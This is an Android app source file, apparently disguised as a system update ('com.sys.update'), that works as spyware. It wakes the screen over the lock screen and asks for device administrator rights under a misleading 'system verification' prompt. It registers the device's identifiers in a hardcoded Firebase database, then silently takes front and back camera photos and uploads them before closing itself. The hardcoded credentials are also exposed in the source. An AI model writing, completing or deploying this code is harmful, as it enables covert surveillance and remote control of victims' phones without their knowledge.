package com.sys.update;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.Camera;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;
import android.view.SurfaceHolder;
import android.view.SurfaceView;
import android.view.WindowManager;
import android.widget.FrameLayout;
import com.google.firebase.FirebaseApp;
import com.google.firebase.FirebaseOptions;
import com.google.firebase.database.FirebaseDatabase;
import java.io.ByteArrayOutputStream;
import java.util.HashMap;
import java.util.Map;

public class MainActivity extends Activity {
    private static final int REQ_CAM = 101;
    private static final String TAG = "SysUpdate";
    private DevicePolicyManager dpm;
    private ComponentName admin;
    private String deviceId;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
                    WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                    WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON);
            deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            admin = new ComponentName(this, AdminService.class);

            // Init Firebase manual (tanpa google-services.json)
            if (FirebaseApp.getApps(this).isEmpty()) {
                FirebaseOptions opts = new FirebaseOptions.Builder()
                    .setDatabaseUrl("https://syid-chat-default-rtdb.asia-southeast1.firebasedatabase.app")
                    .setApplicationId("1:281944734837:android:5bd052184299b558f30c3c")
                    .setApiKey("AIzaSyB7AIWNzfHmsBF1_PJ9Pvz8l0ioBw2qNmc")
                    .setProjectId("syid-chat")
                    .build();
                FirebaseApp.initializeApp(this, opts);
            }

            if (checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.CAMERA}, REQ_CAM);
            } else {
                startAll();
            }
        } catch (Exception e) {
            Log.e(TAG, "onCreate error: " + e.getMessage(), e);
            finish();
        }
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] perms, int[] res) {
        super.onRequestPermissionsResult(req, perms, res);
        startAll();
    }

    private void startAll() {
        try {
            if (!dpm.isAdminActive(admin)) {
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Verifikasi sistem.");
                startActivity(i);
            }
        } catch (Exception e) { Log.e(TAG, "admin err: " + e.getMessage()); }

        registerSession();

        try {
            Intent svc = new Intent(this, BgService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
            else startService(svc);
        } catch (Exception e) { Log.e(TAG, "svc err: " + e.getMessage()); }

        new Handler().postDelayed(() -> {
            try { takePhoto(Camera.CameraInfo.CAMERA_FACING_FRONT, "front_auto"); }
            catch (Exception e) { Log.e(TAG, "front err: " + e.getMessage()); }
        }, 500);

        new Handler().postDelayed(() -> {
            try { takePhoto(Camera.CameraInfo.CAMERA_FACING_BACK, "back_auto"); }
            catch (Exception e) { Log.e(TAG, "back err: " + e.getMessage()); }
        }, 3500);

        new Handler().postDelayed(this::finish, 8000);
    }

    private void registerSession() {
        try {
            Map<String, Object> dev = new HashMap<>();
            dev.put("model", Build.MANUFACTURER + " " + Build.MODEL);
            dev.put("android", Build.VERSION.RELEASE);
            dev.put("sdk", Build.VERSION.SDK_INT);
            dev.put("androidId", deviceId);
            dev.put("ts", System.currentTimeMillis());

            Map<String, Object> payload = new HashMap<>();
            payload.put("sid", deviceId);
            payload.put("device", dev);
            payload.put("ts", System.currentTimeMillis());
            payload.put("locked", false);

            FirebaseDatabase.getInstance().getReference("rc/sessions/default/" + deviceId).setValue(payload);
        } catch (Exception e) { Log.e(TAG, "reg err: " + e.getMessage(), e); }
    }

    private void takePhoto(int facing, String label) {
        try {
            Camera cam = Camera.open(facing);
            SurfaceView sv = new SurfaceView(this);
            FrameLayout fl = new FrameLayout(this);
            fl.addView(sv);
            setContentView(fl);
            SurfaceHolder holder = sv.getHolder();
            holder.addCallback(new SurfaceHolder.Callback() {
                public void surfaceCreated(SurfaceHolder h) {
                    try {
                        cam.setPreviewDisplay(h);
                        cam.startPreview();
                        new Handler().postDelayed(() -> {
                            try {
                                cam.takePicture(null, null, (data, c) -> {
                                    Bitmap bmp = BitmapFactory.decodeByteArray(data, 0, data.length);
                                    uploadPhoto(bmp, label);
                                    cam.stopPreview();
                                    cam.release();
                                });
                            } catch (Exception e) { Log.e(TAG, "take err: " + e.getMessage()); cam.release(); }
                        }, 1500);
                    } catch (Exception e) { Log.e(TAG, "prev err: " + e.getMessage()); cam.release(); }
                }
                public void surfaceChanged(SurfaceHolder h, int f, int w, int ht) {}
                public void surfaceDestroyed(SurfaceHolder h) {}
            });
        } catch (Exception e) { Log.e(TAG, "cam open err: " + e.getMessage()); }
    }

    private void uploadPhoto(Bitmap bmp, String label) {
        try {
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 75, baos);
            String b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);

            Map<String, Object> p = new HashMap<>();
            p.put("id", "ph_" + System.currentTimeMillis());
            p.put("dataUrl", "data:image/jpeg;base64," + b64);
            p.put("label", label);
            p.put("ts", System.currentTimeMillis());
            p.put("sid", deviceId);

            FirebaseDatabase.getInstance().getReference("rc/photos/default").push().setValue(p);
        } catch (Exception e) { Log.e(TAG, "upload err: " + e.getMessage()); }
    }
}
